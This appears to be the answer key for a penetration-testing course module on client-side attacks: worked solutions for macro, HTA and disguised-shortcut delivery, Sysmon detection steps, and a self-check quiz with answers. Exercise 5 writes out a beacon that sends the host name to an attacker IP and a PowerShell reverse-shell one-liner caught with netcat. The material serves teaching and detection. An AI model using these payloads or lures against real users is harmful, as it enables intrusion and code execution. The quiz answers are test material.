# Answers: Client-Side Attacks — worked solutions and quiz

Course: PEN-200 (Penetration Testing with Kali Linux) · Module 08 · Level 200 (OSCP)

Worked solutions for every lab exercise, then a self-check quiz. Exact build numbers, User-Agent
strings and timestamps depend on your VM image and the day you run it, so match the **shape** of the
output, not the exact digits. All commands run on your own isolated host-only lab; payloads are inert
markers only. Replace `192.168.56.10` with your attacker IP and `192.168.56.20` with your victim IP.
Attacker commands run on Kali; victim commands run in Windows PowerShell (elevated where noted). Do not
read this until you have attempted all six exercises.

The "flags" are strings your own payloads write — there is nothing hidden to find. The learning is in
confirming execution and then reading the telemetry you generated.

## Exercise 1 — Recon: fingerprint from a web bug

Start the logging listener on the attacker (the handler from `content.md`, saved as `webbug.py`):

```bash
python3 webbug.py          # listens on 0.0.0.0:8000, logs method, path, User-Agent
```

On the victim, browse to `http://192.168.56.10:8000/beacon.gif` (or embed it in a local test HTML page
and open that). The attacker log prints:

```
FROM 192.168.56.20 /beacon.gif
UA   Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.2210.133
```

Reading it:

- `Windows NT 10.0` → Windows 10 (or 11; both report 10.0 — confirm with build if you can).
- `Win64; x64` → 64-bit OS, so 64-bit payloads/interpreters are fine.
- `Edg/120` on a Chromium `537.36` engine → Microsoft Edge 120.

**Decision:** a Windows host means an Office macro is the highest-probability first choice (if Office is
present and macros are not blocked); the HTA is the fallback because it needs only `mshta.exe`, which
ships on every Windows install. You chose the format *from the leak*, never from a scan — the point of
the exercise. If you can also obtain a sample `.docx` from the environment,
`unzip -p sample.docx docProps/app.xml` reveals the exact Office build to target.

## Exercise 2 — Office / LibreOffice macro

**With Microsoft Word.** Open Word → new document → `Alt+F11` (VBA editor) → double-click
`ThisDocument` → paste the `AutoOpen`/`Document_Open` macro from `content.md`. Save As →
**Word Macro-Enabled Document (`.docm`)** as `payload.docm`. Copy it onto the victim via the shared
folder or clipboard (a **local** copy, so no Mark-of-the-Web). Open it; a yellow bar offers **Enable
Content**; clicking it runs `AutoOpen`.

**With LibreOffice (no licence).** Tools → Macros → Edit Macros, put the `OnDocOpen` Basic sub from
`content.md` in the document's *Standard* module (store **in the document**, not My Macros). Tools →
Customize → Events → select **Open Document** → Macro → bind to `OnDocOpen`, and set the scope to the
document. Save as `.odt`/`.doc`. Close and reopen; allow macros when prompted.

Verify on the victim:

```powershell
Get-Content C:\Users\Public\pwned_marker.txt
# -> FLAG-CLIENT-MACRO executed as student at 12/16/2026 ...
Get-Process calc,CalculatorApp -ErrorAction SilentlyContinue   # calc window is open
```

Entry point matters: Word fires `AutoOpen`/`Document_Open`; Excel fires `Workbook_Open` (in
`ThisWorkbook`). The `.docm`/`.xlsm` extension is required — a `.docx` silently discards the VBA. The
marker contents are your flag; record them.

**Dead end worth knowing:** if nothing happens and no "Enable Content" bar appears even on a local copy,
check Trust Center → Macro Settings is not set to "Disable all without notification" (that is the
hardened policy you *simulate* in Exercise 3, not the default dev setting).

## Exercise 3 — Mark-of-the-Web blocks the macro

Reset to the clean snapshot. Apply MotW to the same file, the realistic way (download it over HTTP) or
directly:

```powershell
# direct: stamp the internet zone onto the file
Add-Content -Path .\payload.docm -Stream Zone.Identifier -Value "[ZoneTransfer]`r`nZoneId=3"
# confirm the zone is present
Get-Content -Path .\payload.docm -Stream Zone.Identifier
```

Open it. Instead of the yellow "Enable Content" bar you now get a **red banner**: *"SECURITY RISK —
Microsoft has blocked macros from running because the source of this file is untrusted,"* with a
**Learn More** link and **no button to enable the macro.** Verify the payload did **not** run:

```powershell
Test-Path C:\Users\Public\pwned_marker.txt   # -> False
```

Why: since Office build 16.0.15601 (2022), the *"Block macros from running in Office files from the
Internet"* behaviour is on by default and keys off Mark-of-the-Web (`ZoneId=3`). The combination —
MotW present **and** the internet-macro block enabled — removes the user's ability to consent, which is
the whole defensive thesis. Attacker counter-moves you should *name* (not perform on third parties):
delivering inside container formats that historically dropped MotW (ISO/IMG, some archives), or abusing
a Trusted Location — both are why attachment-type blocking (Detection section) matters.

## Exercise 4 — HTA and malicious shortcut

**HTA.** Save `report.hta` (from `content.md`) in the attacker web root and serve it:

```bash
python3 -m http.server 80        # in the dir containing report.hta
```

On the victim, browse to `http://192.168.56.10/report.hta` → **Open** (not Save/edit). Edge hands the
file to `mshta.exe`, which runs the VBScript as a trusted local process — it is **not** confined by the
browser sandbox, which is the entire reason HTA is useful. Confirm:

```powershell
Get-Content C:\Users\Public\pwned_marker.txt   # includes the FLAG-CLIENT-HTA line
```

**Shortcut.** Build it on the victim with the PowerShell from `content.md`; adjust `IconLocation` to any
installed app (or `shell32.dll,1` if Acrobat is absent). Double-click `Invoice.pdf.lnk` on the Desktop —
Explorer hides the `.lnk` extension, so it reads as `Invoice.pdf`. The target
`cmd.exe /c powershell -w hidden ...` runs:

```powershell
Get-Content C:\Users\Public\pwned_marker.txt   # now also shows the FLAG-CLIENT-LNK line
```

Record which process ran each: `mshta.exe` → `calc.exe` for the HTA; `explorer.exe` → `cmd.exe` →
`powershell.exe` → `calc.exe` for the shortcut. Those trees are the Exercise 6 detection evidence.

**Dead end:** if browsing the HTA shows raw HTML/text, it was opened in the browser or a text editor
instead of `mshta`. Ensure the extension is `.hta` and you chose "Open," or run it explicitly:
`mshta http://192.168.56.10/report.hta`.

## Exercise 5 — Confirm the callback

Add the beacon line (from `content.md`) to the macro and the HTA:

```vba
CreateObject("MSXML2.XMLHTTP").Open "GET", _
    "http://192.168.56.10:8000/cb?host=" & Environ("COMPUTERNAME"), False
```

Run `webbug.py` (or `python3 -m http.server 8000`) on the attacker and re-fire the payload on the
victim. The attacker log shows:

```
FROM 192.168.56.20 /cb?host=WIN10-VICTIM
UA   Mozilla/5.0 ... (the XMLHTTP / WinHTTP user agent)
```

That request *is* stage five: execution confirmed out-of-band, plus a second fingerprint. The real-world
swap: instead of a GET, the payload launches an interpreter that connects back to a listener you run —
e.g. the macro runs `powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('192.168.56.10',4444);..."`
and you catch it with:

```bash
nc -lvnp 4444     # real engagement: a reverse shell as DOMAIN\user lands here
```

Keep the lab inert (beacon only); understand the mechanism — Office/`mshta` spawns an interpreter that
makes an outbound connection — is identical, which is why Sysmon Event ID 3 (network connect from an
Office/`mshta` process) is such a strong detection.

## Exercise 6 — Capstone: recon-driven delivery + defender switch

**Attack.** Reset to clean. Recon (Ex.1) said Windows 10 x64. If Office is installed and macros aren't
hardened, deliver the macro doc locally and enable content; otherwise deliver the HTA. Either way the
marker drops and the beacon hits your log — proof of execution as the logged-on user.

**Defender switch — read your own telemetry.** On the victim:

```powershell
# Sysmon process-creation events (Event ID 1): find the suspicious parent/child
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 200 |
  Where-Object { $_.Id -eq 1 } | ForEach-Object { $_.Message } |
  Select-String "ParentImage|Image|CommandLine"
```

You are looking for the exact trees your attack made:

- Macro: `ParentImage: ...\WINWORD.EXE` → `Image: ...\calc.exe` (and, in the reverse-shell variant,
  `...\powershell.exe` with a hidden/encoded command line).
- HTA: `ParentImage: ...\mshta.exe` → `Image: ...\calc.exe`.
- Shortcut: `ParentImage: ...\explorer.exe` → `cmd.exe` → `powershell.exe`.

Correlate the other IDs:

```powershell
# Event ID 11 (file create) -> the dropped marker
# Event ID 3 (network connect) -> the beacon to 192.168.56.10
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 500 |
  Where-Object { $_.Id -in 3,11 } | Select-Object -First 10 TimeCreated, Id, Message
```

And the native equivalent (Security 4688 with command-line auditing from setup):

```powershell
Get-WinEvent -FilterHashtable @{LogName='Security';Id=4688} -MaxEvents 50 |
  Where-Object { $_.Message -match 'WINWORD|mshta|powershell|calc' }
```

**Mitigation to name (map to the stage it breaks):**

| Control | Stage broken | Why |
|---------|-------------|-----|
| "Block macros from the internet" + MotW | 4 (execute) | Removes the "Enable Content" path for internet files |
| ASR: *Block Office apps from creating child processes* | 4-5 | Macro can't spawn `cmd`/`powershell`/`calc` |
| ASR: *Block JS/VBScript from launching downloaded exe* | 4-5 | Hits HTA/script stagers |
| Gateway block of `.hta`/`.lnk`/`.iso` attachments | 3 (deliver) | Payload never reaches the user |
| WDAC/AppLocker enforce | 4-5 | Unsigned stagers can't run at all |

A complete `clientside.md` capstone entry has: the recon-justified payload choice, the marker + beacon
proof, the specific parent→child tree with its Event IDs (Sysmon 1 / Security 4688, plus 3 and 11), and
one named control mapped to its stage. That round trip — build the attack, then detect it — is the
module's core skill.

## Self-check quiz

1. Why can a client-side attack compromise a host that external port scanning cannot even see?
2. Name the Word, Excel, and (one) LibreOffice auto-execution entry points that run macro code when a
   document opens.
3. Why must an Office macro payload be saved as `.docm`/`.xlsm` rather than `.docx`/`.xlsx`?
4. What is `mshta.exe`, and why does running a payload through it bypass the browser's security sandbox?
5. In Exercise 3, the macro was blocked with no "Enable Content" button. Which two conditions together
   produced that block, and what file attribute do they rely on?
6. Why is a `.lnk` shortcut (or a `.library-ms` file) an effective lure even though it carries no
   document content?
7. During reconnaissance, name two distinct things a victim's HTTP `User-Agent` tells you, and one thing
   Office document metadata (`docProps/app.xml`) tells you.
8. Give the parent→child process relationships a defender would hunt for to catch (a) a macro payload and
   (b) an HTA payload, and name one Sysmon Event ID that records them.
9. What does the "Block all Office applications from creating child processes" ASR rule stop, and why
   should you deploy ASR rules in Audit mode first?
10. The lab payload only pops `calc.exe`. In a real report, how should you describe its actual impact,
    and why is "it popped calc" an inadequate finding?

### Answers

1. The target does not expose a reachable, vulnerable service; it sits behind NAT/firewall. A
   client-side attack makes the **user** execute your code, so the connection originates from inside the
   perimeter (as that user) — no inbound reachability is needed.
2. Word: `AutoOpen()` or `Document_Open()`. Excel: `Workbook_Open()` (in `ThisWorkbook`; older
   `Auto_Open()` also). LibreOffice: a Basic sub bound to the document's **Open Document** event (e.g.
   `OnDocOpen`).
3. The modern Open XML `.docx`/`.xlsx` formats cannot store VBA; saving silently drops the macro. The
   macro-enabled `.docm`/`.xlsm` formats carry the `vbaProject.bin` that holds the code.
4. `mshta.exe` is a signed, trusted Microsoft binary that executes HTML Applications (HTML + VBScript/
   JScript) as a **local desktop process**, not inside the browser. So the script can instantiate COM
   objects like `WScript.Shell` and launch arbitrary processes, which the browser sandbox would forbid.
5. The *"Block macros from running in Office files from the Internet"* policy (default on since 2022)
   **and** the file carrying **Mark-of-the-Web** (`Zone.Identifier`, `ZoneId=3`). Together they replace
   the "Enable Content" prompt with a hard block.
6. The displayed name and icon are fully attacker-controlled and Explorer hides the `.lnk` extension, so
   it masquerades as a PDF/folder; the stored target runs any command (e.g. hidden PowerShell). A
   `.library-ms` renders as a benign Library and can point Explorer at a remote share hosting a staged
   payload, and historically dodged MotW prompts. No document or macro engine is required — only a
   double-click.
7. User-Agent: OS family and version (`Windows NT 10.0`), bitness (`Win64; x64`), and the browser/engine
   and version (e.g. `Edg/120`) — any two. `app.xml` reveals the exact Office application and build that
   saved the document, so you know which Office version to target.
8. (a) Macro: `WINWORD.EXE`/`EXCEL.EXE` → `cmd.exe`/`powershell.exe`/`calc.exe`. (b) HTA: `mshta.exe` →
   `calc.exe`/`powershell.exe`. Both are captured by **Sysmon Event ID 1** (process creation) — or
   Windows Security **4688** with command-line auditing.
9. It prevents Office applications (Word/Excel/etc.) from spawning child processes, which kills the
   macro → interpreter → payload step that nearly every Office macro attack depends on. Deploy in Audit
   mode first because legitimate business macros/add-ins may legitimately spawn children; audit shows
   what would break before you enforce and cause outages.
10. Report it as **arbitrary code execution as the logged-on user** (`DOMAIN\user`) from a user-opened
    file — a full foothold inside the perimeter from which privilege escalation and lateral movement
    follow. "It popped calc" understates impact: `calc.exe` is only a visible, harmless stand-in for any
    command, including a reverse shell; the finding is the *execution primitive*, not the calculator.
